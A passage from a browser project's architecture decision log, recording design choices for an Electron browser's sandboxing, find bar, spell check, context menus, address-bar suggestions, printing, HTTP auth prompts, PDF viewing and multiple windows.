- `electron-winstaller`'s install script (pulled in by electron-builder for the unused
  Squirrel.Windows target) stays denied in `allowScripts` (D-008); NSIS does not need it.
- The packaged app is smoke-tested by launching the real binary
  (`scripts/smoke-packaged.ts`), because the fuses disable the inspector Playwright needs.
  The only app change for it is an info log line, "browser UI loaded"; there is no test
  hook or environment switch in the app.

**Rejected:** `electron-builder.yml` (cannot express env-driven signing or share the fuse
table); Electron Forge (D-001 already chose electron-vite; Forge would duplicate the
build); signing ad hoc through electron-builder (`identity: "-"`), which with the hardened
runtime needs `disable-library-validation` for little benefit on unsigned builds.

**Open:** the bundle id is a placeholder; Windows and Linux packages and the signing path
are untested.

---

### D-036 — Never run unsandboxed: no AppImage, a startup guard; no node_modules in the package (2026-11-30)

**Context:** an independent review of M10 found that electron-builder 26.18's AppImage
target writes `Exec=AppRun --no-sandbox %U` into the desktop entry (unless
`toolsets.appimage` or `executableArgs` are set) and generates an `AppRun` that adds
`--no-sandbox` whenever `unshare -Ur true` fails, an intentional fallback. On Ubuntu 24.04
the AppImage would have started with Chromium's sandbox off.

**Decision:**

- **Linux ships as a deb only** in Phase 1. Its desktop entry runs the binary without
  extra switches, and its post-install script installs an AppArmor profile (or makes
  `chrome-sandbox` SUID only where user namespaces are missing). AppImage returns once it
  can be built without the `--no-sandbox` fallback.
- **A packaged build refuses to start** when its command line has `--no-sandbox`,
  `--no-zygote-sandbox`, `--disable-gpu-sandbox` or `--disable-seccomp-filter-sandbox`,
  whoever added it: it logs, shows an error dialog and exits with code 1. The check is the
  first thing `src/main/index.ts` does; placed after `app.enableSandbox()` it did not see
  `--no-sandbox` (observed on macOS). Switches that only choose a sandbox mechanism
  (`--disable-setuid-sandbox`, `--disable-namespace-sandbox`) are allowed. Unpackaged runs
  are not checked.
- `scripts/verify-package.ts` fails on any AppImage and on a `.deb` whose desktop entry or
  install scripts carry a sandbox-disabling switch.
- **No `node_modules` in the package:** the main bundle includes its libraries
  (`externalizeDeps: false`, as the preloads already did), and `zod` moves to
  `devDependencies` like React and the other bundled libraries; it is still the runtime
  validation library of D-005, only shipped inside `out/`. `app.asar` drops from 726 files
  (zod's sources and tests included) to 11. `scripts/verify-build.ts` fails if the main
  bundle imports anything but `electron` and `node:` modules. This supersedes D-035's "the
  app's runtime dependencies are unchanged (`zod` only)". Consequence: `npm audit
--omit=dev` now covers nothing; bundled libraries are audited with the full `npm audit`.

Also from the review: `npm run dist:*` now go through `scripts/dist.ts`, which forwards extra
arguments to electron-builder (they used to land on the verification script); Windows
signing is off unless `DAINAMO_SIGN=1` (`win.signExecutable`), matching macOS; the
AppUserModelID is set in packaged builds only; Electron's generic Bluetooth and
audio-capture usage texts are replaced with accurate ones; the smoke test passes
`--use-mock-keychain`.

**Rejected:** keeping the AppImage with `executableArgs: []` (the generated `AppRun` would
still add `--no-sandbox` on its own); a guard that also applies to development runs (not
needed to protect users, and it would get in the way of diagnosing sandbox problems).

### D-037 — Find in page: page-first on macOS, a bar above the content, main-owned state (2026-11-30)

**Context:** D-030 left Cmd/Ctrl+F to the page and D-031 did not bind it. Daily use needs
find in page. Online editors (Google Docs, VS Code for the web, Figma) bind Cmd/Ctrl+F
themselves, and Chrome lets them: its own find bar opens only when the page did not handle
the key.

**Decision:**

- **Keys.** Find (Cmd/Ctrl+F), Find Next (Cmd/Ctrl+G; F3 on Windows/Linux) and Find
  Previous (Shift+Cmd/Ctrl+G; Shift+F3 on Windows/Linux) are commands under an explicit
  Edit menu (as in Safari and Chrome). This amends D-031's table.
- **macOS: page first.** The commands are marked `pageFirst` there: the
  `before-input-event` dispatcher leaves the keys alone and the commands run from their
  menu accelerators. Chromium sends a key equivalent to the renderer first and passes an
  unhandled one on to the main menu (`performKeyEquivalent`), so a page that calls
  `preventDefault()` keeps the key.
- **Windows and Linux: reserved.** There the same route would depend on the window's
  accelerator manager receiving keys a WebContentsView did not handle, in a window whose
  title bar (and menu bar) is hidden; nothing about that is verified. The find keys are
  therefore dispatched and consumed like every other shortcut (D-030), which works without
  the menu, and pages there cannot keep Ctrl+F, Ctrl+G or F3. No hidden alias menu items:
  as for other commands, only the first binding is a menu accelerator.
- **Placement:** a 40 px row above the content area, like the permission and external-app
  bars, so the page shrinks rather than being covered (Safari's placement). It is not
  shown over the error or crash panel, and Cmd/Ctrl+F does nothing there.
- **Main owns the state** (`TabState.find`: query, active match, matches, status) in a
  `FindInPage` per tab (`src/main/tabs/find-in-page.ts`). The browser UI sends
  `find:set-query`, `find:step` and `find:close`; queries are at most 1,000 characters.
  Main searches with `findInPage(text, { findNext: false, forward })` (follow-up requests,
  which in Electron 45 report at once; `findNext: true` starts a new session and answers
  200–400 ms later) and ignores every `found-in-page` result whose request id is not the
  latest. Closing calls `stopFindInPage('keepSelection')` (the match stays selected, as in
  Chrome) and focuses the page.
- **Navigation:** when a new document commits (`did-navigate`) the session stops
  (`clearSelection`); the bar stays open with its query and an empty count until the user
  searches again (Enter). A navigation that never commits (stopped, 204, a download) and
  same-document navigation keep the results. A crash closes the bar. Chromium re-runs a
  live session on the new document and reports it under the old request id (observed), so
  those results are ignored.
- Each tab has its own bar state; unloaded (restored, not yet loaded) tabs have none.

**Consequences:** on macOS the page-first path cannot be tested with automated real key
presses: keys sent with `sendInputEvent` or CDP never reach menu accelerators (D-030), and
the test machine allows no synthetic OS key events. The e2e tests run the menu items and
check that the page receives Cmd+F; that an unhandled real key press opens the bar rests
on Chromium's key routing and needs a manual check. Windows and Linux have not been run at
all.

**Rejected:** reserving Cmd+F on macOS (breaks editors' own find); page first through menu
accelerators on Windows/Linux (unverifiable route, see above); a floating overlay at the
top right like Chrome's (needs an overlay view stacked on the page, and covers page
content); a find bar in the page through a preload (web content has no preload).

### D-038 — Spell check on macOS only, with the OS checker (2026-11-30)

**Context:** `secureWebPreferences()` set `spellcheck: false`. Context menus can offer
suggestions. On macOS Electron uses the system spell checker (local). On Windows and Linux
Chromium's spellcheck service uses Hunspell dictionaries and downloads missing ones from a
Google CDN. That service belongs to the session, not the webContents: with
`spellcheck: false` in every webContents a session still initialized its dictionaries
(`spellcheck-dictionary-initialized`, observed on macOS).

**Decision:** on macOS spelling stays on (`spellcheck: true`, the sessions' default). On
Windows and Linux `spellcheck` is false and every session, the default one (browser UI)
and `persist:browsing` included, is configured as Electron creates it (`session-created`,
`src/main/security/spellcheck.ts`): `setSpellCheckerEnabled(false)`,
`setSpellCheckerLanguages([])` (no dictionaries to load or download) and
`setSpellCheckerDictionaryDownloadURL('http://127.0.0.1:9/')`, so a download that somehow
started would not leave the machine. (The last two are no-ops on macOS.) Suggestions (at
most five), "No Guesses Found" and "Add to Dictionary" appear in the context menu of a
misspelled word.

**Add to Dictionary:** Electron writes the word to the session's custom dictionary
(`Custom Dictionary.txt` in the profile's partition directory) and, on macOS, to the
user's system dictionary, shared with other apps (per Electron's documentation and source;
not exercised here, to keep the test machine's dictionary untouched). "Clear browsing
data" does not clear it, as in Chrome; removing a word from it would also remove it from
the system dictionary. A failed add is logged.

**Consequences:** no spell checking on Windows/Linux until dictionaries can be bundled or
fetched with consent (a local-first product makes no silent network requests). That no
download starts there is not verified: check in the Linux container by listening for the
session's `spellcheck-dictionary-download-begin` and watching network requests. macOS
suggestions are not verified end to end either: in the test environment Chromium reported
no misspelled words at all, even in a bare Electron window, so they need a manual check.

### D-039 — Native context menus built from pure templates; actions checked when they run (2026-11-30)

**Decision:**

- Tab pages and the browser UI get native menus (`Menu.buildFromTemplate` +
  `popup({ window })`) from `context-menu` events in main. `context-menu-items.ts` is pure
  and unit tested: it turns Chromium's params and a small context into entries; Electron
  code only shows them and runs actions. The listeners are detached when the tab closes.
- **Groups:** spelling; link (Open Link in New Tab, which opens a background tab to the right
  like a middle click; Copy Link Address for any link); image (Open Image in New Tab, Save
  Image, Copy Image, Copy Image Address); editable (Undo, Redo, Cut, Copy, Paste, Paste and
  Match Style, Select All, enabled from `editFlags`); selection (Copy, "Go to <host>" when
  the selection is a web address, "Search <engine> for “…”"); page (Back, Forward, Reload).
- **Open in New Tab** follows the rule for `window.open` and `target=_blank`
  (`isNewTabTarget`): web pages only, from web and internal pages alike. Internal pages'
  `dainamo:` links open in place, never in a new tab, as their popups never do. The rule
  needs no source URL, so no URL the renderer reports (`pageURL`, `frameURL`) is used.
- **Inspect** appears in unpackaged runs only; packaged builds have no DevTools entry point.
- **Save Image** goes through the M8 download pipeline (`webContents.downloadURL`). The tab's
  download budget (D-028) gets a one-off grant per request for that URL (30 s, at most 16
  pending), so a page that spent its budget cannot make the user's own save fail, and the
  save does not spend the page's budget. The grant cannot be tied to our own request:
  Electron reports the page's origin as the initiator of `downloadURL` downloads too, the
  same as for the page's own. A page that downloads the same URL at that moment may use
  the grant; it then downloads exactly what the user asked for, and the user's request
  falls back on the budget. Observed in Electron 45: `downloadURL` requests carry the page
  as initiator (`Sec-Fetch-Site: cross-site` from another site, `SameSite=Strict` cookies
  withheld, `Lax` sent), the same as a download link in the page.
- **Untrusted input is bounded first.** Chromium hands over the whole selection (20 million
  characters when a page selects a large body), so the builder looks at most at 4,000 code
  units of it (a search query is at most 1,000 characters), ignores link and image URLs
  longer than Chromium's 2 MiB limit, and scans at most 20 spelling suggestions; labels
  look at most at four code units per shown character. Unbounded, a right click blocked the
  main process for 0.5 s at 10 million characters and 2.9 s at 40 million. "Go to" is
  offered only when the whole selection (at most 2,048 characters) is the address.
- **Labels** made from page text or settings (selection, engine name, host) are stripped of
  control, bidi and zero-width characters, collapsed to one line, truncated by code point
  and `&`-escaped (Electron treats `&` as a mnemonic). "Go to" shows the URL's host only,
  cut from the left when long so its registrable end stays visible (as `OriginText`).
- **Staleness:** each menu captures the tab's document generation when it opens. Actions
  that act on the live page (Back, Forward, Reload, Copy Image, edit commands, spelling,
  Inspect) run only if the tab still shows that document; actions that carry their own data
  (copy text, open or save a URL) always run.
- **Tab strip:** right-clicking a tab asks main through `tabs:show-context-menu` (chrome only,
  `{ tabId }`, the tab must belong to the sender's window). Main shows New Tab to the Right,
  Reload, Duplicate, Close Tab, Close Other Tabs, Close Tabs to the Right and Reopen Closed
  Tab, run by `TabManager` and the command registry. Right-clicking a tab does not select it.
  The menu opens at the pointer, also when opened from the keyboard (Shift+F10 or the menu
  key), where Chrome opens it at the tab.

**Rejected:** an HTML menu in the browser UI (would have to be drawn over the page, which
is a separate view, and gives up native menu behavior and accessibility); the
`electron-context-menu` package (a new runtime dependency for a few dozen lines).

**Not done:** media (video/audio) items, "Save Link As", "Open Link in New Window", Look Up
and Services on macOS.

### D-040 — Address-bar dropdown in an overlay WebContentsView, a `suggestions` surface (2026-11-30)

**Context:** the address-bar dropdown (D2) must cover the top of the page. A tab's native
`WebContentsView` always paints above the browser UI's DOM, so a dropdown drawn by the
browser UI would be hidden under the page. Moving the page down (as the find bar and the
permission bar do) would make the page jump on every keystroke.

**Decision:**

- **One overlay view per window** (`src/main/suggestions/suggestion-overlay.ts`), created
  on first use with `secureWebPreferences()` in the default session (the browser UI's,
  which serves only `dainamo://ui` and holds no site data), registered with the new
  contents role `suggestions`. It loads `dainamo://ui/suggestions` (a small React app in
  `src/renderer/suggestions` under the browser UI's CSP) with its own preload
  (`src/preload/suggestions.ts`). Its background is transparent and it uses
  `setBorderRadius`, so its rounded corners show the page under them.
- **Attached only while open:** `show` adds it to the window's content view last, above the
  tab view. It is added again if a tab view was attached since, and `TabManager` re-raises
  it whenever it attaches a tab view (`onViewAttached`, e.g. a crashed tab's replacement).
  `hide` removes it. Its bounds come from the address bar's rectangle, which the UI reports
  (`overlayBounds`, clamped to the window). If its renderer crashes, the view is detached
  and closed (which unregisters it) and a new one is created on the next show.
- **It never keeps the focus.** The keyboard stays in the address bar, which tells main
  which row is highlighted. When the overlay's webContents gets the focus (a click), main
  focuses the browser UI again; rows call `preventDefault` on mousedown. When the bar blurs
  because the whole UI lost the focus, the bar leaves the decision to main and keeps the
  dropdown open.
- **Main dismisses it** and tells the UI with `suggestions:dismissed` when:
  - the window blurs, resizes, or enters or leaves fullscreen;
  - a tab's page gets the focus;
  - the active tab changes.

  The UI closes it on Esc, on a focus move inside the UI, on Enter and on navigation.

- **A new surface, `{ kind: 'suggestions' }`:**
  - The resolver grants it only to a registered `suggestions` webContents whose top frame
    is on the browser UI's origin.
  - It may call exactly two channels: `suggestions:overlay-get-state` and
    `suggestions:overlay-pointer` (`{ requestId, index, action: 'open' | 'remove' }`,
    nothing else).
  - Main relays a click only for a row of the result it is showing. It sends it as
    `suggestions:pointer` to that window's browser UI, which acts on it like a key press.
  - The overlay cannot navigate, query or remove anything itself.
- **Main resolves every action.** The browser UI's channels (`suggestions:query`,
  `:open`, `:remove`, `:show-overlay`, `:hide-overlay`) carry a request id and a row index,
  never a URL. Each window's `SuggestionSession`:
  - keeps its 4 newest results by request id (`RECENT_RESULTS`). The UI may act on a
    result that is no longer the newest: the user pressed Down or removed a row while a
    newer answer was on its way, and the UI drops that answer to keep what the user
    picked. An answer older than all kept ones is returned but not kept;
  - resolves the index against the result the UI names;
  - checks that the tab belongs to the sender's window;
  - re-validates the target:
    - page rows must be http(s) and openable (`NavigationRefused` otherwise);
    - searches are built from the current engine's template;
    - tab rows must name a tab still in that window;
    - what was typed goes through the same `classifyInput` path as Enter.

**Consequences:**

- A second kind of trusted renderer exists, with a narrower surface than the browser UI.
- Web content and internal pages get nothing new. The e2e tests check that the channels are
  forbidden from a web page with either preload and from an unregistered view on
  `dainamo://ui/suggestions`, and that the internal bridge has no suggestions API.
- The overlay shows main's rows as text only.
- Playwright's clicks do not move the focus between views, so the tests did not exercise
  the focus hand-back after a real mouse click (see the D2 limitations).

**Rejected:**

- Drawing the dropdown in the browser UI and shrinking the tab view while it is open: the
  page jumps.
- A `<webview>` or iframe: forbidden by the architecture.
- Making the overlay a child `BrowserWindow`: a separate OS window brings focus, stacking
  and Mission Control problems.
- Letting the overlay call `suggestions:open` directly: that would be a second renderer
  that can navigate tabs.

### D-041 — Suggestion ranking: local sources, frecency tiers, indexed bounded queries (2026-11-30)

**Context:** suggestions are requested on every keystroke and computed in the main process.
History can hold tens of thousands of pages. Lookups must be fast, local and predictable.

**Decision:**

- **Sources:** history, bookmarks and the window's other open http(s) tabs; nothing else
  (no network, D-044). `createSuggestionProvider` asks history for at most 40 candidates
  and bookmarks for at most 40, then adds the tabs. The pure `rankSuggestions`
  (`src/shared/suggestions/rank.ts`) merges and ranks them and builds at most 8 rows.
- **Match tiers** (`classifyMatch`, best first):
  1. `host-prefix`: the typed word starts the host, ignoring the scheme and `www.`. IDN
     hosts also match by their punycode form.
  2. `url-prefix`: the typed word starts the URL and reaches into the path.
  3. `word`: every typed word starts a word of the URL or title.
  4. `substring`: every typed word appears somewhere in the URL or title.

  A higher tier always ranks above a lower one.

- **Within a tier, frecency:** `weight(age of last visit) × (visits + 3 × typed visits)`.
  The weights are Firefox-like: 100, 70, 50, 30 and 10 for a last visit under 4 days,
  under 14, under 31, under 90, and older. Visits are capped at 100 and typed visits at 50.
  A bookmark adds 300 and an open tab 200.
- **Typed visits:** migration 007 adds `history_visits.typed` (the visit started from the
  address bar: typed, or a row picked there) and `history_urls.typed_count`, recounted
  from the visits whenever visits are deleted or moved, like `visit_count`. So clearing
  recent history, deleting entries or expiry also forgets their typed visits. A visit
  replaced by its tab (pushState coalescing, the visit budget) keeps its flag, and a typed
  commit that replaces the tab's last visit makes it typed. The flag is tracked per tab
  from the load to the commit (`TypedNavigation`): redirects keep it; any other
  navigation, a failed load, and a typed load that stays in the same document
  (`page#x`) end it, so a later page-initiated load of that URL is not typed.
- **Indexed and bounded queries:**
  - `history_urls.match_key` is the URL lowercased, without `http(s)://` and `www.`. It is
    computed by `urlMatchKey` and backfilled in SQL by the migration.
  - It is indexed, so a typed prefix is a range seek
    (`match_key >= ? AND match_key < ? || '\uffff'`), ordered by typed count, visits and
    recency, with `LIMIT 40`.
  - Words in the middle of URLs or titles are searched only among the 5,000 most recently
    visited pages (through the `history_urls_last_visit_at` index) and the 5,000 newest
    bookmarks (through `bookmarks_created_at`, also added by 007).
  - The 007 backfill rewrites every `history_urls` row once, at the first start after the
    upgrade, a one-time cost that grows with history (about 0.1 s for 100,000 pages in an
    in-memory database on an M-series Mac; more on a slow disk).
  - A unit test with 50,000 pages checks that each lookup stays under 50 ms (about 5 ms
    measured on an M-series Mac) and that the query plans use the indexes.
- **Rows:**
  - Rows are deduplicated by the history key (credentials and fragment ignored). An open
    tab wins over a bookmark, and a bookmark over plain history.
  - The row for what was typed is always present: first, or second after an inline
    completion. It is worded as `addressHint` would word it.
  - URL-like text without a scheme also gets a "Search <engine>" row, last.
  - The page equal to what was typed is not repeated.
  - Only history rows are removable.
- **Stale answers:**
  - The browser UI numbers its requests and applies an answer only if it is the latest
    (`createRequestSequence`). Highlighting a row, pressing Esc or closing the dropdown
    invalidates pending ones.
  - An answer that arrives after the caret moved is applied without its inline
    completion.
  - Main keeps the 4 newest results (D-040), so the result the UI acts on can still be
    resolved. If it cannot (or its row cannot be opened), the UI does what Enter does with
    the typed text instead of showing an error.

**Consequences:**

- SQLite's `lower()` and `instr` work on ASCII and bytes. Titles with uppercase non-ASCII
  letters may miss word matches. URLs are stored as ASCII, so URL matching is unaffected.
- Old pages are still found by host prefix. Once 5,000 newer pages have been visited, they
  are no longer found by a word in the middle of their title.

**Rejected:**

- FTS5: more storage and write cost for a result of about 50 rows. Revisit with Phase 5
  memory.
- Loading all history into memory.
- A utility process: lookups take a few milliseconds.

### D-042 — Inline completion: host roots only, when typing forward and confident (2026-11-30)

**Context:** inline autocomplete saves typing but must never change what the user meant.
An independent review found that the first version turned a complete host the user typed
into a longer one: with `paypal.com/` and `paypal.com.evil.io/a` in history, typing
`paypal.com` completed `paypal.com.evil.io/` and Enter opened it. Visits through links,
which pages can cause, counted as confidence.

**Decision:**

- **When the bar completes:** all of these must hold:
  - the input event is `insertText` (not a deletion, paste or composition);
  - the caret is at the end;
  - the text has no space and is still inside a host;
  - the best row is a `host-prefix` match;
  - **the exact host wins:** no matching page has exactly the typed host (with or without
    `www.`). What was typed then stays row 0, as in Chrome;
  - **no labels after a dotted name:** text with a dot is never extended by more labels
    (`paypal.com` is never completed to `paypal.com.evil.io/`, even when that host was
    typed before or `paypal.com` is unknown);
  - **not past another known host:** the completed host does not extend another matching
    host by labels (`paypal` is not completed to `paypal.com.evil.io/` when `paypal.com` is
    in history);
  - **IP addresses are typed in full:** after an IP address only a port is completed
    (`127.0.0.1` → `127.0.0.1:8080/`); `192.168.1.1` never becomes `192.168.1.10/`;
  - **confidence:** the completed host was typed in the address bar before
    (`typed_count`) or is bookmarked. Link visits do not count.
- **What it completes:** that host's root only (`git` → `github.com/`, with the added tail
  selected), never into a path.
- **Keys:**
  - Typing the next letters of a completion keeps it until main answers.
  - Enter opens the completed row (the host root).
  - Backspace or Delete removes the selected tail. No completion comes back until the user
    types forward again.
  - The first Esc removes the completion and closes the dropdown. The next Esc restores the
    page URL, as before.

**Consequences:** `mail.google` is not completed to `mail.google.com/` (a dotted name is
not extended); `example.c` still completes to `example.com/` within the label, and
`example.co` does not when `example.co` itself is in history.

**Rejected:**

- Completing to full URLs: surprising paths.
- Completing after a paste or a deletion: it fights the user.
- Counting link visits as confidence: pages can cause them.

### D-043 — Dropdown behavior: shown only with pages; keys and removal (2026-11-30)

**Decision:**

- **When it opens:** only when there is at least one page row. With only "what you typed"
  (and the search row) it stays closed. The hint next to the bar already says what Enter
  does, so plain typing looks as before.
- **Keys:**
  - **Up/Down** move the highlight, stopping at the ends, and put the row's text in the bar
    (its URL without `https://`). Down opens the dropdown when it is closed and the bar has
    been edited.
  - **Enter** opens the highlighted row. On the typed row it is exactly the old Enter.
  - **Esc**, pressed first, goes back to what was typed and closes the dropdown.
  - A highlighted open tab shows "Switch to tab" as the hint. Activating it never reloads
    the tab.
- **Tab is left alone:** it moves the focus out of the bar as before, which closes the
  dropdown. Chrome uses Tab to move through rows; we keep one way to do that (the arrows)
  and the normal focus order.
- **Removal:**
  - Shift+Delete on a highlighted history row, or the row's x button, deletes the page from
    history through the history service's `deleteUrl`. That removes all its visits and its
    favicon link (unless it is bookmarked), and makes the D-029 announcement that drops it
    from back/forward lists. Then the bar asks for suggestions again. Until the new answer
    arrives, the typed row is selected, so Enter does what it does with the typed text.
  - Bookmarks and tabs cannot be removed from the dropdown.
- **Mouse:** hovering highlights a row only in the overlay. A click opens the row as Enter
  would. Middle clicks and modifier clicks are not handled.
- **Row content:**
  - Icons are Lucide: globe, search, star and window. A tab row shows its favicon only when
    the tab's state already has it as a `data:` URL.
  - All row text is rendered as text, with matched spans in `<strong>`.

### D-044 — No remote search suggestions (2026-11-30)

**Context:** mainstream browsers send every keystroke in the address bar to the search
engine for query suggestions.

**Decision:** Dainamo sends nothing while the user types. Suggestions come only from the
profile (history, bookmarks) and the window's open tabs. Remote suggestions could return
only as an explicit opt-in per engine, off by default, whose setting names what is sent and
to whom. Tracked in `MISSING_FEATURES.md`.

**Consequences:** there are no "people also search for" completions. Search rows only
repeat what was typed.

### D-045 — Printing: page-first Cmd+P on macOS, one browser-started dialog per window; window.print() left to Chromium (2026-11-30)

**Context:** D3 adds printing. The print key collides with web apps that print their own
way (online editors), as Cmd+F did (D-037). `webContents.print()` opens the system print
dialog and returns at once; its callback runs when the dialog closes.

**Decision:**

- **Command `print`** ("Print…" on macOS, "Print" elsewhere; File menu, Cmd/Ctrl+P, and
  "Print…" in the page context menu) prints the active tab with `webContents.print()`.
  Like find (D-037), the key is **page-first on macOS** (a menu accelerator, which runs only
  for keys the page did not handle) and **reserved on Windows/Linux** through the
  `before-input-event` dispatcher.
- **One browser-started dialog per window** (`PrintGuard` in
  `src/main/tabs/print-guard.ts`): another Print while one is open is ignored and logged.
  The slot is released when the dialog's callback runs, when the holding tab navigates to a
  new document, crashes or closes (in case Chromium never calls back), and after 10 minutes
  in any case.
- **What prints:** web pages, PDFs (the viewer prints the PDF itself) and internal pages.
  Not the new-tab page, not a tab whose error or crash panel shows (the panel is drawn by
  the browser UI, not the page), and the context menu offers Print only where it works.
- **Page-initiated `window.print()`** is left to Chromium. Observed in Electron 45 on macOS:
  it opens an app-modal system print panel, blocks the page's renderer inside the call
  (main keeps running), and never goes through `WebContents.prototype.print`; there is no
  main-process event to gate or count it. Its limits are therefore Chromium's: the panel is
  modal (one at a time), and Chromium's renderer throttles prints not started by the user
  (`ScriptingThrottler` in `PrintRenderFrameHelper`: after 3, a 2–32 s backoff). That
  throttle was read from Chromium's source, not measured: the system panel cannot be
  dismissed by automation here. Closing a tab does not dismiss its panel, and quitting waits
  for it. **Any tab can do this, including background tabs and tabs of other windows**: the
  app-modal panel then appears over whatever the user is doing, without saying which tab
  asked. The PDF viewer's own Print button goes the same way and bypasses `PrintGuard`.

**Rejected:** overriding `window.print` with an injected script (web pages get no preload,
and a main-world override is trivially undone); a custom print preview (large; not
needed for a first version).

**Not done:** print preview, print to PDF as its own command, page setup, gating
`window.print()` (needs a hook Electron 45 does not have). Windows and Linux were never run.

### D-046 — HTTP authentication: Chrome's model for the main frame, same-origin requests only, the keyboard never taken (2026-11-30)

**Context:** sites behind Basic/Digest auth, and authenticating proxies, raise Electron's
`login` event. Unhandled, Electron cancels it and the user sees the 401 body. A credential
prompt is a phishing target: a page should not make the browser ask for a password in
another site's name, show it over another site's page, or catch keys meant for something
else.

**Decision:**

- **Handler:** `src/main/navigation/http-auth.ts` handles `app.on('login')` for every
  webContents and always calls `preventDefault()`. Only tabs can prompt; the browser UI,
  internal pages and other webContents are cancelled at once.
- **Policy** (`evaluateAuthChallenge`, `src/shared/http-auth.ts`, pure and unit tested):
  - the request must be http(s);
  - the main-frame navigation itself prompts (Electron reports no frame, so it is the
    request for navigation whose URL is the main frame's pending target, after redirects;
    a subframe navigating to exactly that URL is taken for the main frame, which is
    harmless because the main frame's own request is then challenged by the same server);
  - otherwise the tab must show a web page (not `dainamo:`), and
  - a proxy challenge prompts (named as the proxy), and
  - a request on another origin than the tab's top-level document (cross-origin
    subresource or iframe) is **cancelled without a prompt**; same-origin ones prompt.
- **Main-frame challenges use Chrome's model** (`AuthPrompts`, `src/main/tabs/auth-prompts.ts`):
  the challenge is cancelled at once so the server's 401 page commits, and the prompt is
  shown over it. The address bar, the security chip and the page are then the site that
  asks, also after a redirect from another site. Sign in keeps the credentials in memory
  for at most 30 s and reloads; the reload's challenge for that URL is answered with them,
  once. A reload of a page reached by POST re-submits the form, as in Chrome. Proxy
  challenges and same-origin subresources and frames keep Electron's callback waiting
  while the prompt shows (there is no page to commit), for at most 3 minutes: Electron
  gives no signal when the page aborts the request or removes its frame.
- **The prompt** is a bar between the toolbar and the content area (like the permission
  prompt), not over the page: "Sign in to <origin>" with `OriginText` (cut from the left),
  or "The proxy <host:port> requires a user name and password"; the realm is shown as
  attributed text ("The site says: “…”"), stripped of control/bidi/zero-width characters,
  one line, at most 100 characters. "Wrong user name or password." when the server refused
  what was just sent (`firstAuthAttempt` false); "Not secure: sent unencrypted" for a site
  on plain http other than loopback. User name and password (`type=password`,
  `autocomplete=off`) fields; Sign in has the 750 ms activation delay (pointer clicks and
  Enter are ignored until armed, and again after the window regains focus).
- **Keyboard focus:** the prompt takes the focus only from the page: main checks
  `webContents.isFocused()` when it shows the prompt (or the user's own answer was just
  refused) and only then focuses the browser UI and sets `takeFocus`. The browser UI also
  never moves the focus while another of its fields is focused and was typed in within the
  last 2 s. Enter and Sign in work only once the user has engaged with the prompt (a click
  in it, moving into a field themselves, or typing in it after the delay), so a page that
  raises a prompt while the user types elsewhere cannot catch the rest of the typing and an
  Enter.
- **Lifetime:** one prompt per tab; other challenges while it shows are cancelled (logged
  once). A main-frame navigation starting, committing or failing, a crash or closing the
  tab ends it. Cancel closes it (a waiting request gets the 401).
- **Credentials** travel only over `auth:resolve-request` (browser UI only;
  `{tabId, requestId, credentials: {username ≤ 1,024, password ≤ 4,096} | null}`, strict
  object), are matched to the request id, handed to Chromium (or kept ≤ 30 s for the
  reload) and never stored or logged. `username` joins the redacted log keys (a test checks
  a sign-in answer is redacted). Chromium's HTTP auth cache keeps them for the session's
  lifetime; "Clear browsing data" (site data) clears it with `clearAuthCache()`.

**Rejected:** a native dialog (no origin styling or activation delay); prompting over the
old page with the pending URL faked into the address bar (two sources of truth for the
security state); prompting for cross-origin frames as Chrome does (it shows the frame's
origin, but an embed borrowing the top-level site's context is the phishing case this
avoids; such frames now fail with 401); letting a newer challenge replace a stale prompt
(a page could keep the prompt changing under the user); storing credentials (needs the
password manager, see `MISSING_FEATURES.md`).

**Not done:** saving credentials; Windows and Linux never run; NTLM/Negotiate (Kerberos)
single sign-on was not tested. In e2e, `isFocused()` is stubbed (the test window may not
have the OS focus), so main's focus check was verified in unit tests and by hand only.

### D-047 — PDFs open in Electron's built-in viewer, with one narrow navigation exception (2026-11-30)

**Context:** Electron 45 ships Chromium's PDF viewer as a component extension. Without
changes, PDFs showed a blank viewer: our navigation guard denied its internal frame.

**Decision:**

- **No `plugins: true`.** The viewer works with `secureWebPreferences()` unchanged
  (observed). PDFium runs in a sandboxed renderer on the PDF's origin.
- **Navigation exception:** `chrome-extension:` stays forbidden except for
  `chrome-extension://mhjfbmdgcfjbbpaeojofohoefgiehjai/…` (the viewer's id, Chromium's
  constant), in a **subframe**, navigated **from the viewer itself**. A web page can never
  frame, open or navigate to it, and it can never become a tab's document.
- **The tab** stays on the PDF's URL (address bar, history, session). Chromium titles the
  page "host/path"; the tab instead uses the decoded file name from the URL
  (`fileNameTitle`) when the document has no title of its own, recorded in history. A
  `Content-Disposition` file name is not used: Electron does not expose the main frame's
  response headers without a `webRequest` listener. Find in page searches the PDF's text;
  Print prints it.
- **Downloads:** a PDF sent with `Content-Disposition: attachment` downloads as before. The
  viewer's Download button saves through the M8 pipeline (configured folder, file name,
  quarantine flag, listed). Clicks in the viewer (an out-of-process frame) never reach the
  tab's `input-event`, so they cannot refill the download budget (D-028); instead, while
  the viewer shows the tab's own document (the viewer's PDF frame has the tab's URL),
  downloads of exactly that URL are allowed up to 5 times a minute. No page script runs in
  a PDF document, and an HTML page embedding a PDF does not qualify. e2e clicks the button
  with a user gesture inside the viewer frame, twice: synthetic mouse events
  (`sendInputEvent`) do not reach that frame, so a real pointer click was not automated.
- **Cross-origin iframes:** a PDF in an iframe shows in the viewer inside that frame (its
  own origin and process); the tab's URL and title stay the embedding page's.

**Rejected:** PDF.js (a large runtime dependency); downloading every PDF (a daily-driver
gap).

**Not done:** the viewer's annotation saving and its "open with" menus were not exercised;
Windows and Linux never run. Check by hand: click the viewer's Download button twice.

### D-048 — Multiple windows: commands act on their own window, the most recent one otherwise; tabs move without reloading (2026-11-30)

**Context:** Phase 1 opened one window, though every window already had its own
`TabManager`. A daily-driver browser needs more than one window.

**Decision:**

- Cmd/Ctrl+N and File → New Window open a regular window with a new tab. New windows
  cascade 24 px from the most recent window, kept inside that display's work area.
- **Which window a command acts on:** the window whose page or browser UI sent it, then the
  focused window, then the most recently focused one (`WindowOrder`). A menu click with no
  focused window (macOS) therefore acts on the window the user last used.
- **Move Tab to New Window** (tab context menu, enabled with more than one tab) hands the
  tab's live `WebContentsView` to a new window: `TabManager.release` detaches it and
  `adoptMoved` registers it with the new window's hooks (`Tab.setHooks`). The page is not
  reloaded and keeps its state. The window it left removes its listeners on the page, so it
  keeps no reference to it. An unloaded (restored, never activated) tab moves as its
  saved entries. A window's only tab cannot be moved.
- **Session restore** saves and restores every regular window (as before, one saved window
  per ordinal). **Window bounds are not saved**: storing them needs a migration, and D5
  owns the next one. Restored windows open at the default size, cascaded.
- **Last window:** on macOS, closing the last window keeps the app running and `activate`
  opens a window; on Windows and Linux closing the last window quits (unchanged). Private
